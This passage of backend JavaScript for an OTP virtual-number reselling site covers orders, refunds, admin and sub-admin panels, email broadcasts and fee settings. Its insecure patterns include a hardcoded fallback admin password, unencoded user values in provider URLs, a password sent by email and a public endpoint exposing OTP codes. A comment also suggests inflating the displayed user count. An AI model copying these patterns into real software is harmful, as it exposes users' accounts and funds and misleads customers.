});


// 🚀 Cancel / Resend OTP Manual (RACE CONDITION SAFE & TYPO PROOF)
app.post('/api/otp/set_status', protect, async (req, res) => {
    // 👉 PERBAIKAN: Pastikan input yang diterima disaring murni menjadi 'cancel'
    let rawAction = req.body.action_status || req.body.status || req.body.action; 
    if (!rawAction) return res.status(400).json({ success: false, message: 'Parameter aksi tidak valid' });
    
    let action_status = String(rawAction).toLowerCase().trim();
    if (action_status === 'canceled') action_status = 'cancel'; // Paksa format sesuai provider

    try {
        const trx = await Transaction.findOne({ trxId: req.body.trxId, userId: req.user._id });
        if (!trx) return res.status(404).json({ success: false, message: 'Transaksi tidak ditemukan' });

        if (trx.status === 'canceled' || trx.status === 'completed') {
            return res.status(400).json({ success: false, message: 'Transaksi sudah selesai atau dibatalkan' });
        }

        const response = await axios.get(`${settings.provider.rumahotp_url}/v1/orders/set_status?order_id=${trx.rumahOtpId}&status=${action_status}`, {
            headers: { 'x-apikey': RUMAHOTP_KEY, 'Accept': 'application/json' }
        });

        const d = response.data;

        if (d.success) {
            // 👉 PERBAIKAN: Logika Refund akan jalan dengan aman sekarang
            if (action_status === 'cancel') {
                const updatedTrx = await Transaction.findOneAndUpdate(
                    { _id: trx._id, status: { $nin: ['canceled', 'completed'] } }, 
                    { $set: { status: 'canceled' } }, 
                    { new: true } 
                );

                if (updatedTrx) {
                    const user = await User.findById(req.user._id);
                    user.balance += trx.amount; 
                    await user.save();
                }
            }
            res.json({ success: true, message: `Status berhasil diubah!` });
        } else {
            const errorMsg = d.error && d.error.message ? d.error.message : (d.message || 'Gagal mengubah status di provider');
            res.status(400).json({ success: false, message: errorMsg });
        }
    } catch (err) {
        let errorMsg = 'Gangguan koneksi ke server provider';
        if (err.response && err.response.data && err.response.data.error && err.response.data.error.message) {
            errorMsg = err.response.data.error.message;
        }
        res.status(400).json({ success: false, message: errorMsg });
    }
});



// ==========================================
// 7. ENDPOINTS: STATS & HISTORY
// ==========================================
app.get('/api/stats', async (req, res) => {
    try {
        await connectDB();

        // 1. Ambil jumlah user real dari MongoDB
        const totalUsers = await User.countDocuments();
        const totalTrx = await Transaction.countDocuments({ status: 'success' });

        // 2. Ambil jumlah layanan real dari RumahOTP
        const resServices = await axios.get(`${settings.provider.rumahotp_url}/v2/services`, { headers: { 'x-apikey': process.env.RUMAHOTP_API_KEY } });
        const realTotalLayanan = resServices.data.success ? resServices.data.data.length : 850;

        // 3. Ambil jumlah negara real dari RumahOTP (menggunakan service_id WhatsApp=14 sebagai sampel)
        const resCountries = await axios.get(`${settings.provider.rumahotp_url}/v2/countries?service_id=14`, { headers: { 'x-apikey': process.env.RUMAHOTP_API_KEY } });
        const realTotalNegara = resCountries.data.success ? resCountries.data.data.length : 185;

        // Kirim data gabungan ke frontend index.html
        res.json({ 
            success: true, 
            total_layanan: realTotalLayanan, 
            total_user: totalUsers, // Anda bisa menambahkan +15000 jika ingin menaikkan pamor
            total_negara: realTotalNegara, 
            trx_berhasil: totalTrx 
        });
    } catch (err) { 
        res.status(500).json({ success: false, message: "Gagal memuat statistik realtime" }); 
    }
});



// ==========================================
// ENDPOINTS: NOTIFIKASI & INFORMASI
// ==========================================

// --- [USER] API UNTUK HALAMAN INFORMASI.HTML ---

// 1. Ambil daftar informasi
app.get('/api/user/notifications', protect, async (req, res) => {
    try {
        await connectDB();
        const notifs = await Notification.find().sort({ createdAt: -1 }).limit(30);
        res.json({ success: true, data: notifs });
    } catch (err) { 
        res.status(500).json({ success: false, message: err.message }); 
    }
});

// 2. Tambah jumlah View (Dilihat)
app.post('/api/h2h/info/view', protect, async (req, res) => {
    try {
        await connectDB();
        const { info_id } = req.body;
        if(info_id) {
            await Notification.findByIdAndUpdate(info_id, { $inc: { views: 1 } });
        }
        res.json({ success: true });
    } catch (err) { res.status(500).json({ success: false }); }
});

// 3. Tambah jumlah interaksi (Like / Fire)
app.post('/api/h2h/info/interact', protect, async (req, res) => {
    try {
        await connectDB();
        const { info_id, type } = req.body; // type = 'like' atau 'fire'
        if(info_id && type) {
            const updateField = type === 'like' ? { likes: 1 } : { fire_count: 1 };
            await Notification.findByIdAndUpdate(info_id, { $inc: updateField });
        }
        res.json({ success: true });
    } catch (err) { res.status(500).json({ success: false }); }
});


// --- [ADMIN] API UNTUK MANAJEMEN ADMINNOTIF.HTML ---

// 4. Ambil semua data (untuk tabel riwayat Admin)
app.get('/api/admin/notifications', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const data = await Notification.find().sort({ createdAt: -1 });
        res.json({ success: true, data });
    } catch (err) { 
        res.status(500).json({ success: false, message: err.message }); 
    }
});

// 5. Buat pengumuman baru (Teks / Gambar Popup)
app.post('/api/admin/notifications', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const { title, message, icon, category } = req.body;

        if (!title || !message) {
            return res.status(400).json({ success: false, message: "Judul & Pesan wajib diisi" });
        }

        const newNotif = await Notification.create({ title, message, icon, category });
        res.json({ success: true, data: newNotif });
    } catch (err) { 
        res.status(500).json({ success: false, message: err.message }); 
    }
});

// 6. Hapus pengumuman
app.delete('/api/admin/notifications/:id', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        await Notification.findByIdAndDelete(req.params.id);
        res.json({ success: true, message: 'Berhasil dihapus' });
    } catch (err) { 
        res.status(500).json({ success: false, message: err.message }); 
    }
});



// Endpoint: Login Admin Kustom
app.post('/api/admin/login', async (req, res) => {
    try {
        const { username, password } = req.body;

        // ==================================================
        // SILAKAN UBAH USERNAME DAN PASSWORD ADMIN DI SINI
        // ==================================================
        const ADMIN_USER = process.env.ADMIN_USERNAME || "adminnokos";
        const ADMIN_PASS = process.env.ADMIN_PASSWORD || "rahasia123";

        if (username === ADMIN_USER && password === ADMIN_PASS) {
            // Buat token khusus dengan role 'superadmin'
            if (!process.env.JWT_SECRET) return res.status(500).json({ success: false, message: 'JWT_SECRET belum diatur di server' });

            const token = jwt.sign({ role: 'superadmin' }, process.env.JWT_SECRET, { expiresIn: '1d' });
            return res.json({ success: true, token, admin: { username: ADMIN_USER } });
        } else {
            return res.status(401).json({ success: false, message: 'Username atau Password Admin salah!' });
        }
    } catch (error) {
        res.status(500).json({ success: false, message: error.message });
    }
});



// Endpoint: Ambil Semua User (Beserta Statistik Mereka)
app.get('/api/admin/users', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const users = await User.find().select('-password').sort({ joinDate: -1 });

        const usersWithStats = await Promise.all(users.map(async (u) => {
            const totalTrx = await Transaction.countDocuments({ userId: u._id });
            const totalOtp = await Transaction.countDocuments({ userId: u._id, type: 'order_otp', status: { $in: ['success', 'completed'] } });
            const totalDepo = await Transaction.countDocuments({ userId: u._id, type: 'deposit', status: 'success' });

            return {
                _id: u._id,
                username: u.username,
                email: u.email,
                balance: u.balance,
                joinDate: u.joinDate,
                stats: { totalTrx, totalOtp, totalDepo }
            };
        }));

        res.json({ success: true, data: usersWithStats });
    } catch (err) { res.status(500).json({ success: false, message: err.message }); }
});

// Endpoint: Tambah / Kurangi Saldo User
app.post('/api/admin/users/balance', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const { targetUserId, action, amount } = req.body; // action = 'add' atau 'subtract'
        const val = parseInt(amount);

        if (!val || val <= 0) return res.status(400).json({ success: false, message: 'Nominal tidak valid' });

        const targetUser = await User.findById(targetUserId);
        if (!targetUser) return res.status(404).json({ success: false, message: 'User tidak ditemukan' });

        if (action === 'add') {
            targetUser.balance += val;
        } else if (action === 'subtract') {
            if (targetUser.balance < val) return res.status(400).json({ success: false, message: 'Saldo user kurang dari nominal yang ingin dikurangi' });
            targetUser.balance -= val;
        }

        await targetUser.save();
        res.json({ success: true, message: `Saldo berhasil di${action === 'add' ? 'tambahkan' : 'kurangi'}`, newBalance: targetUser.balance });
    } catch (err) { res.status(500).json({ success: false, message: err.message }); }
});

// ==========================================
// ENDPOINT KHUSUS: Top 10 Users (Dapat Diakses User Biasa)
// ==========================================
app.get('/api/user/top-10', protect, async (req, res) => {
    try {
        await connectDB();

        // 1. Ambil semua user
        const users = await User.find().select('_id username joinDate');

        // 2. Hitung total transaksi sukses per user
        const usersWithStats = await Promise.all(users.map(async (u) => {
            // Hitung hanya transaksi yang sukses/completed (Bisa disesuaikan jika ingin semua trx)
            const totalTrx = await Transaction.countDocuments({ 
                userId: u._id,
                status: { $in: ['success', 'completed'] } 
            });

            return {
                username: u.username,
                totalSuccessTrx: totalTrx
            };
        }));

        // 3. Urutkan dari yang terbanyak dan ambil 10 teratas
        const top10 = usersWithStats
                        .sort((a, b) => b.totalSuccessTrx - a.totalSuccessTrx)
                        .slice(0, 10);

        res.json({ success: true, data: top10 });
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// ==========================================
// 1. ENDPOINT UNTUK MENGAMBIL DATA SETTING
// ==========================================
app.get('/api/admin/settings', protectAdmin, async (req, res) => {
    try {
        await connectDB();

        const subAdminCount = await SubAdmin.countDocuments();
        const isSplit = subAdminCount > 0;
        const otpFee = 300;
        const depoFee = settings.deposit.admin_fee || 0;

        // Kirim nilai admin_fee deposit DAN fee order OTP ke frontend
        // Beserta informasi profit bersih Super Admin
        res.json({ 
            success: true, 
            admin_fee: depoFee,
            otp_admin_fee: otpFee, 
            // 👉 Info Tambahan Keuangan
            is_fee_split: isSplit,
            super_admin_net_deposit: isSplit ? (depoFee / 2) : depoFee,
            super_admin_net_otp: isSplit ? (otpFee / 2) : otpFee
        });
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// ENDPOINT: Hapus User Permanen
app.delete('/api/admin/users/:id', protectAdmin, async (req, res) => {
    try {
        const userId = req.params.id;

        // 1. Hapus User dari database
        const deletedUser = await User.findByIdAndDelete(userId);

        if (!deletedUser) {
            return res.status(404).json({ success: false, message: 'User tidak ditemukan di database.' });
        }

        // 2. Hapus seluruh riwayat transaksinya agar database tidak penuh (Opsional tapi sangat disarankan)
        await Transaction.deleteMany({ userId: userId });

        res.json({ success: true, message: 'User & Riwayat transaksinya berhasil dihapus permanen.' });
    } catch (err) {
        // Tampilkan error aslinya di Vercel Logs!
        console.error("ERROR SAAT HAPUS USER:", err); 
        res.status(500).json({ success: false, message: 'Gagal menghapus user. Cek log Vercel.' });
    }
});

// 2. ENDPOINT: Blokir / Buka Blokir IP User
app.post('/api/admin/users/block-ip', protectAdmin, async (req, res) => {
    const { userId, isBlocked } = req.body;
    try {
        const user = await User.findById(userId);
        if (!user) return res.status(404).json({ success: false, message: 'User tidak ditemukan' });

        user.isIpBlocked = isBlocked;
        await user.save();

        res.json({ success: true, message: isBlocked ? 'IP User Berhasil Diblokir!' : 'Blokir IP Dibuka!' });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal mengubah status IP.' });
    }
});

// ==========================================
// ENDPOINT: PPOB ADMIN (RUMAHOTP)
// ==========================================

// 1. Ambil Profil & Saldo Provider (RumahOTP)
app.get('/api/admin/provider-profile', protectAdmin, async (req, res) => {
    try {
        const response = await axios.get(`${settings.provider.rumahotp_url}/v1/user/balance`, {
            headers: { 'x-apikey': RUMAHOTP_KEY, 'Accept': 'application/json' }
        });
        res.json(response.data); // Meneruskan respons utuh dari RumahOTP
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal mengambil data dari provider' });
    }
});

// 2. Ambil Daftar Produk (Difilter HANYA DANA)
app.get('/api/admin/ppob/products', protectAdmin, async (req, res) => {
    try {
        const response = await axios.get(`${settings.provider.rumahotp_url}/v1/h2h/product`);
        if(response.data.success) {
            // Filter hanya produk yang brand-nya 'dana'
            const danaProducts = response.data.data.filter(p => p.brand && p.brand.toLowerCase() === 'dana');

            // Urutkan dari harga termurah ke termahal
            danaProducts.sort((a, b) => a.price - b.price);

            res.json({ success: true, data: danaProducts });
        } else {
            res.json({ success: false, message: 'Gagal memuat produk' });
        }
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// 3. Eksekusi Transaksi H2H
app.post('/api/admin/ppob/order', protectAdmin, async (req, res) => {
    const { target, product_id } = req.body;
    try {
        const response = await axios.get(`${settings.provider.rumahotp_url}/v1/h2h/transaksi/create?target=${target}&id=${product_id}`, {
            headers: { 'x-apikey': RUMAHOTP_KEY, 'Accept': 'application/json' }
        });
        res.json(response.data);
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// ==========================================
// ENDPOINT: Ambil Statistik Global & Riwayat Transaksi Terbaru
// ==========================================
app.get('/api/admin/dashboard', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const totalUsers = await User.countDocuments();

        // Hitung total transaksi yang sukses
        const successOTP = await Transaction.countDocuments({ type: 'order_otp', status: { $in: ['success', 'completed'] } });
        const successDeposit = await Transaction.countDocuments({ type: 'deposit', status: 'success' });

        // Hitung Total Saldo Seluruh User
        const allUsers = await User.find({}, 'balance');
        const totalUserBalance = allUsers.reduce((sum, user) => sum + (user.balance || 0), 0);

        // ========================================================
        // 👉 PERBAIKAN: Hitung Total Profit Akumulatif LANGSUNG DARI DATABASE
        // ========================================================
        // Cari SEMUA transaksi yang sukses dan jumlahkan kolom 'fee'-nya
        const allSuccessTrx = await Transaction.find({ status: { $in: ['success', 'completed'] } }, 'fee');
        const totalProfitGlobal = allSuccessTrx.reduce((sum, trx) => sum + (trx.fee || 0), 0);
        // ========================================================

        // Ambil 50 transaksi terakhir berserta username pelakunya
        const recentTrx = await Transaction.find()
            .sort({ createdAt: -1 })
            .limit(50)
            .populate('userId', 'username');

        res.json({
            success: true,
            stats: { 
                totalUsers, 
                successOTP, 
                successDeposit,
                totalUserBalance,
                totalProfit: totalProfitGlobal // 100% Akurat dari DB
            },
            transactions: recentTrx
        });
    } catch (err) { 
        res.status(500).json({ success: false, message: err.message }); 
    }
});


// ==========================================
// ENDPOINT: LAPORAN PENDAPATAN (REVENUE & PROFIT) - FIXED & DINAMIS DB
// ==========================================
app.get('/api/admin/revenue-report', protectAdmin, async (req, res) => {
    try {
        await connectDB();

        // Cari kapan Admin Kedua PERTAMA KALI dibuat
        const oldestSubAdmin = await SubAdmin.findOne().sort({ createdAt: 1 });
        const feeSplitStartDate = oldestSubAdmin ? oldestSubAdmin.createdAt : null;

        // 1. Ambil semua transaksi yang sukses
        const transactions = await Transaction.find({ 
            status: { $in: ['success', 'completed'] } 
        });

        // 2. Siapkan wadah (bucket)
        const report = {
            today: { omset: 0, profit: 0, count: 0, name: "Hari Ini" },
            yesterday: { omset: 0, profit: 0, count: 0, name: "Kemarin" },
            thisWeek: { omset: 0, profit: 0, count: 0, name: "Minggu Ini" },
            thisMonth: { omset: 0, profit: 0, count: 0, name: "Bulan Ini" },
            lastMonth: { omset: 0, profit: 0, count: 0, name: "Bulan Lalu" },
            thisYear: { omset: 0, profit: 0, count: 0, name: "Tahun Ini" },
            lastYear: { omset: 0, profit: 0, count: 0, name: "Tahun Lalu" },
            allTime: { omset: 0, profit: 0, count: 0, name: "All Time" }
        };

        // 3. Konfigurasi Waktu (WIB - Asia/Jakarta)
        const now = new Date(new Date().toLocaleString("en-US", {timeZone: "Asia/Jakarta"}));

        const startOfToday = new Date(now.getFullYear(), now.getMonth(), now.getDate());
        const startOfYesterday = new Date(startOfToday); startOfYesterday.setDate(startOfYesterday.getDate() - 1);
        const dayOfWeek = now.getDay() || 7; 
        const startOfThisWeek = new Date(startOfToday); startOfThisWeek.setDate(startOfToday.getDate() - dayOfWeek + 1);
        const startOfThisMonth = new Date(now.getFullYear(), now.getMonth(), 1);
        const startOfLastMonth = new Date(now.getFullYear(), now.getMonth() - 1, 1);
        const endOfLastMonth = new Date(now.getFullYear(), now.getMonth(), 0, 23, 59, 59);
        const startOfThisYear = new Date(now.getFullYear(), 0, 1);
        const startOfLastYear = new Date(now.getFullYear() - 1, 0, 1);
        const endOfLastYear = new Date(now.getFullYear() - 1, 11, 31, 23, 59, 59);

        // 4. Masukkan data ke masing-masing bucket
        transactions.forEach(trx => {
            const trxDate = new Date(new Date(trx.createdAt).toLocaleString("en-US", {timeZone: "Asia/Jakarta"}));
            const amount = trx.amount || 0;
            
            // 👉 KUNCI KEAKURATAN: Tarik langsung 'fee' yang sudah dikunci saat transaksi berhasil dibuat
            const profitMurni = trx.fee || 0; 
            let profit = 0;

            // Cek apakah transaksi ini terjadi SETELAH Admin Kedua ada (Bagi Hasil 50:50)
            let isSplitForThisTrx = false;
            if (feeSplitStartDate && trx.createdAt >= feeSplitStartDate) {
                isSplitForThisTrx = true;
            }

            // Hitung Profit Final
            if (trx.type === 'deposit' || trx.type === 'order_otp') {
                profit = isSplitForThisTrx ? (profitMurni / 2) : profitMurni;
            }

            const addToBucket = (bucket) => {
                bucket.omset += amount;
                bucket.profit += profit;
                bucket.count += 1;
            };

            // All Time
            addToBucket(report.allTime);

            // Hari Ini & Kemarin
            if (trxDate >= startOfToday) addToBucket(report.today);
            else if (trxDate >= startOfYesterday && trxDate < startOfToday) addToBucket(report.yesterday);

            // Minggu Ini
            if (trxDate >= startOfThisWeek) addToBucket(report.thisWeek);

            // Bulan Ini & Bulan Lalu
            if (trxDate >= startOfThisMonth) addToBucket(report.thisMonth);
            else if (trxDate >= startOfLastMonth && trxDate <= endOfLastMonth) addToBucket(report.lastMonth);

            // Tahun Ini & Tahun Lalu
            if (trxDate >= startOfThisYear) addToBucket(report.thisYear);
            else if (trxDate >= startOfLastYear && trxDate <= endOfLastYear) addToBucket(report.lastYear);
        });

        // 5. Hitung Margin
        for (const key in report) {
            const r = report[key];
            r.margin = r.omset > 0 ? ((r.profit / r.omset) * 100).toFixed(2) : "0.00";
        }

        res.json({ success: true, data: report, is_fee_split: feeSplitStartDate !== null });

    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// ==========================================
// ENDPOINT: KIRIM EMAIL (BROADCAST ATAU SINGLE USER)
// ==========================================
app.post('/api/admin/send-email', protectAdmin, async (req, res) => {
    const { target, subject, message } = req.body;

    try {
        if (!message) return res.status(400).json({ success: false, message: 'Pesan email wajib diisi!' });
        if (!target) return res.status(400).json({ success: false, message: 'Target penerima wajib dipilih!' });

        await connectDB();
        let emailList = [];

        // 1. Cek apakah broadcast atau single
        if (target === 'all') {
            const users = await User.find({}).select('email');
            emailList = users.map(u => u.email).filter(e => e); // Ambil semua email valid
        } else {
            emailList = [target]; // Hanya 1 email target
        }

        if (emailList.length === 0) {
            return res.status(404).json({ success: false, message: 'Target email tidak ditemukan.' });
        }

        // 2. Setup Nodemailer
        const transporter = nodemailer.createTransport({
            host: process.env.SMTP_HOST || 'smtp.gmail.com',
            port: process.env.SMTP_PORT || 465,
            secure: true,
            auth: {
                user: process.env.SMTP_USER,
                pass: process.env.SMTP_PASS
            }
        });

        // 3. Desain Template Email Profesional
        const formattedMessage = message.replace(/\n/g, '<br>');

        const htmlTemplate = `
            <div style="font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background-color: #f8fafc; padding: 40px 20px;">
                <div style="max-width: 600px; margin: 0 auto;">
                    <div style="text-align: center; margin-bottom: 25px;">
                        <img src="https://upload-image-ten.vercel.app/1c0cce.jpg" alt="WarungNokos Logo" style="width: 65px; height: 65px; border-radius: 16px; box-shadow: 0 4px 10px rgba(0,0,0,0.1);">
                        <h2 style="color: #1e3a8a; margin-top: 15px; font-weight: 800; letter-spacing: -0.5px;">WarungNokos</h2>
                    </div>
                    <div style="background-color: #ffffff; padding: 35px 30px; border-radius: 20px; box-shadow: 0 10px 25px -5px rgba(0,0,0,0.05); color: #334155; line-height: 1.7; font-size: 15px;">
                        <h3 style="color: #0f172a; margin-top: 0; border-bottom: 2px dashed #e2e8f0; padding-bottom: 15px; margin-bottom: 20px;">
                            ${subject || 'Notifikasi Resmi WarungNokos'}
                        </h3>
                        <p style="margin: 0;">${formattedMessage}</p>
                    </div>
                    <div style="text-align: center; margin-top: 30px; font-size: 13px; color: #64748b; line-height: 1.5;">
                        <p style="margin: 5px 0;">© ${new Date().getFullYear()} WarungNokos Cloud. All rights reserved.</p>
                        <p style="margin: 5px 0;">Pesan ini dikirim secara otomatis oleh sistem keamanan kami.</p>
                    </div>
                </div>
            </div>
        `;

        // 4. Konfigurasi Pengiriman
        const mailOptions = {
            from: `"WarungNokos Info" <${process.env.SMTP_USER}>`,
            subject: subject || 'Notifikasi Resmi WarungNokos',
            html: htmlTemplate
        };

        // Jika ke semua orang gunakan BCC (agar privasi terjaga), jika 1 orang gunakan TO
        if (target === 'all') {
            mailOptions.bcc = emailList;
        } else {
            mailOptions.to = emailList[0];
        }

        // 5. Eksekusi Kirim
        await transporter.sendMail(mailOptions);

        res.json({ 
            success: true, 
            message: `Email sukses terkirim ke ${target === 'all' ? emailList.length + ' pengguna' : target}!` 
        });

    } catch (err) {
        console.error("Email Error:", err);
        res.status(500).json({ success: false, message: 'Gagal mengirim email. Pastikan settingan SMTP benar.' });
    }
});

// ==========================================
// ENDPOINT: MANAJEMEN ADMIN KEDUA
// ==========================================

// 1. [SUPER ADMIN] Buat Akun Admin Kedua & Kirim Email
app.post('/api/admin/subadmins', protectAdmin, async (req, res) => {
    const { username, email, password } = req.body;
    try {
        await connectDB();
        const existing = await SubAdmin.findOne({ $or: [{ username }, { email }] });
        if (existing) return res.status(400).json({ success: false, message: 'Username/Email sudah terdaftar!' });

        const hashedPassword = await bcrypt.hash(password, 10);
        await SubAdmin.create({ username, email, password: hashedPassword });

        // Kirim Akses via Email
        const transporter = nodemailer.createTransport({
            host: process.env.SMTP_HOST || 'smtp.gmail.com', port: process.env.SMTP_PORT || 465, secure: true,
            auth: { user: process.env.SMTP_USER, pass: process.env.SMTP_PASS }
        });

        const mailOptions = {
            from: `"WarungNokos Pusat" <${process.env.SMTP_USER}>`,
            to: email,
            subject: 'Akses Admin Kedua WarungNokos',
            html: `<div style="font-family:sans-serif; padding:20px;">
                    <h2>Selamat Datang, Partner!</h2>
                    <p>Akun Admin Kedua Anda telah berhasil dibuat.</p>
                    <p><b>Username:</b> ${username}<br><b>Password:</b> ${password}</p>
                    <p>Silakan login di halaman khusus Admin Kedua.</p>
                   </div>`
        };
        await transporter.sendMail(mailOptions);

        res.json({ success: true, message: 'Admin Kedua berhasil dibuat & Email dikirim!' });
    } catch (err) { res.status(500).json({ success: false, message: err.message }); }
});

// 2. [SUPER ADMIN] List Admin Kedua
app.get('/api/admin/subadmins', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const subAdmins = await SubAdmin.find().select('-password');
        res.json({ success: true, data: subAdmins });
    } catch (err) { res.status(500).json({ success: false }); }
});

// 3. [SUPER ADMIN] Hapus Akun Admin Kedua
app.delete('/api/admin/subadmins/:id', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const deletedAdmin = await SubAdmin.findByIdAndDelete(req.params.id);

        if (!deletedAdmin) {
            return res.status(404).json({ success: false, message: 'Admin kedua tidak ditemukan.' });
        }
        res.json({ success: true, message: 'Akun Admin Kedua berhasil dihapus permanen.' });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal menghapus admin.' });
    }
});

// 3. [ADMIN KEDUA] Login Khusus
app.post('/api/subadmin/login', async (req, res) => {
    try {
        await connectDB();
        const { username, password } = req.body;
        const admin = await SubAdmin.findOne({ username });

        if (!admin || !(await bcrypt.compare(password, admin.password))) {
            return res.status(401).json({ success: false, message: 'Kredensial salah!' });
        }

        const token = jwt.sign({ id: admin._id, role: 'adminkedua' }, process.env.JWT_SECRET, { expiresIn: '7d' });
        res.json({ success: true, token, admin: { username: admin.username, balance: admin.balance } });
    } catch (err) { res.status(500).json({ success: false, message: err.message }); }
});

// Middleware Khusus Admin Kedua
const protectSubAdmin = async (req, res, next) => {
    let token;
    if (req.headers.authorization && req.headers.authorization.startsWith('Bearer')) token = req.headers.authorization.split(' ')[1];
    if (!token) return res.status(401).json({ success: false, message: 'Akses ditolak.' });

    try {
        const decoded = jwt.verify(token, process.env.JWT_SECRET);
        if (decoded.role === 'adminkedua') {
            req.subadminId = decoded.id;
            next();
        } else { res.status(403).json({ success: false }); }
    } catch (err) { res.status(401).json({ success: false }); }
};

// 4. [ADMIN KEDUA] Dashboard & Riwayat Global
app.get('/api/subadmin/dashboard', protectSubAdmin, async (req, res) => {
    try {
        await connectDB();
        const me = await SubAdmin.findById(req.subadminId).select('-password');

        // Ambil riwayat transaksi global yang SUKSES
        const transactions = await Transaction.find({ status: { $in: ['success', 'completed'] } })
                                              .sort({ createdAt: -1 }).limit(100).populate('userId', 'username');

        res.json({ success: true, admin: me, transactions });
    } catch (err) { res.status(500).json({ success: false }); }
});

// 5. [ADMIN KEDUA] Tarik Saldo Komisi (PPOB RumahOTP)
app.post('/api/subadmin/withdraw', protectSubAdmin, async (req, res) => {
    const { target_number, product_id, price } = req.body;
    try {
        await connectDB();
        const me = await SubAdmin.findById(req.subadminId);

        if (me.balance < price) return res.status(400).json({ success: false, message: 'Saldo komisi Anda tidak cukup!' });

        // Tembak API PPOB RumahOTP
        const response = await axios.get(`${settings.provider.rumahotp_url}/v1/h2h/transaksi/create?target=${target_number}&id=${product_id}`, {
            headers: { 'x-apikey': process.env.RUMAHOTP_API_KEY, 'Accept': 'application/json' }
        });

        if (response.data.success) {
            me.balance -= price;
            me.totalWithdrawn += price;
            await me.save();
            res.json({ success: true, message: 'Penarikan komisi berhasil diproses!' });
        } else {
            res.status(400).json({ success: false, message: 'Gagal diproses provider.' });
        }
    } catch (err) { res.status(500).json({ success: false, message: err.message }); }
});

// 6. [ADMIN KEDUA] Ambil Daftar Produk PPOB (Untuk Tarik Komisi Otomatis)
app.get('/api/subadmin/products', protectSubAdmin, async (req, res) => {
    try {
        const response = await axios.get(`${settings.provider.rumahotp_url}/v1/h2h/product`);

        if (response.data.success) {
            // 👉 FILTER HANYA BRAND "DANA"
            const danaProducts = response.data.data.filter(p => 
                p.brand && p.brand.toLowerCase() === 'dana'
            );

            // Urutkan dari harga termurah ke termahal
            danaProducts.sort((a, b) => a.price - b.price);

            res.json({ success: true, data: danaProducts });
        } else {
            res.json({ success: false, message: 'Gagal memuat produk dari provider' });
        }
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// Endpoint untuk Generate / Reset API Key User
app.post('/api/user/generate-apikey', protect, async (req, res) => {
    try {
        await connectDB();
        const user = await User.findById(req.user._id);

        // Buat API Key Acak yang Kuat: wn_live_ + 32 Karakter Hex
        const crypto = require('crypto');
        const newApiKey = 'wn-' + crypto.randomBytes(16).toString('hex');

        user.apiKey = newApiKey;
        await user.save();

        res.json({ success: true, message: 'API Key berhasil dibuat ulang!', apiKey: newApiKey });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal membuat API Key.' });
    }
});

// Endpoint untuk On/Off API Key User
app.post('/api/user/toggle-apikey', protect, async (req, res) => {
    try {
        const { isActive } = req.body;
        await connectDB();
        const user = await User.findById(req.user._id);

        user.isApiActive = isActive;
        await user.save();

        res.json({ success: true, message: `API Key berhasil di${isActive ? 'aktifkan' : 'nonaktifkan'}.` });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal mengubah status API Key.' });
    }
});



// ==========================================
// FITUR MAGIC LINK: PUBLIC LIVE TRACKING OTP
// ==========================================
app.get('/api/public/live-otp/:trxId', async (req, res) => {
    try {
        await connectDB();
        // Cari transaksi berdasarkan trxId tanpa perlu user token
        const trx = await Transaction.findOne({ trxId: req.params.trxId });
        
        if (!trx) {
            return res.status(404).json({ success: false, message: 'Link Transaksi tidak valid' });
        }

        // HANYA kirim data yang aman untuk dilihat publik! (Keamanan tingkat tinggi)
        res.json({
            success: true,
            data: {
                trxId: trx.trxId,
                serviceName: trx.serviceName || 'Layanan',
                phoneNumber: trx.phoneNumber || 'Memproses...',
                status: trx.status,
                otp_code: trx.otp_code,
                createdAt: trx.createdAt
            }
        });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Server error' });
    }
});

// ==========================================
// 🚀 SISTEM MAINTENANCE IN-PAGE (MONGODB VER.)
// ==========================================

// 2. Akses Publik: Cek Status MT (Otomatis buat data jika kosong)
app.get('/api/maintenance/status', async (req, res) => {
    try {
        await connectDB();
        let otpMt = await Maintenance.findOne({ target: 'otp' });
        let depMt = await Maintenance.findOne({ target: 'deposit' });
        
        // Jika database masih kosong, buatkan format dasarnya otomatis
        if (!otpMt) otpMt = await Maintenance.create({ target: 'otp' });
        if (!depMt) depMt = await Maintenance.create({ target: 'deposit' });

        res.json({ 
            success: true, 
            data: { otp: otpMt, deposit: depMt } 
        });
    } catch (err) {
        // Jika DB gagal konek, kembalikan false agar web user tidak error
        res.json({ success: false, data: { otp: { active: false }, deposit: { active: false } } });
    }
});

// 3. Akses Admin: Update Status MT ke MongoDB
app.post('/api/admin/maintenance/update', protectAdmin, async (req, res) => {
    const { target, active, endTime, image } = req.body;
    try {
        await connectDB();
        // Update data di database secara permanen
        await Maintenance.findOneAndUpdate(
            { target: target },
            { active: active, endTime: endTime, image: image },
            { upsert: true, new: true } // upsert: jika belum ada, buat baru
        );
        res.json({ success: true, message: `Status MT ${target.toUpperCase()} berhasil diupdate!` });
    } catch (err) {
        res.status(500).json({ success: false, message: 'Gagal mengunci MT di database' });
    }
});

// ==========================================
// ENDPOINT: CONTROL FEE & MARKUP (DINAMIS DB)
// ==========================================

// 1. [ADMIN] Ambil Data Fee Saat Ini
app.get('/api/admin/fee-settings', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const settings = await getAppSettings();
        res.json({ success: true, data: settings });
    } catch (err) {
        res.status(500).json({ success: false, message: err.message });
    }
});

// 2. [ADMIN] Update Fee Persentase
app.post('/api/admin/fee-settings', protectAdmin, async (req, res) => {
    try {
        await connectDB();
        const { otp_markup_percent, deposit_admin_fee } = req.body;
        
        const settings = await getAppSettings();
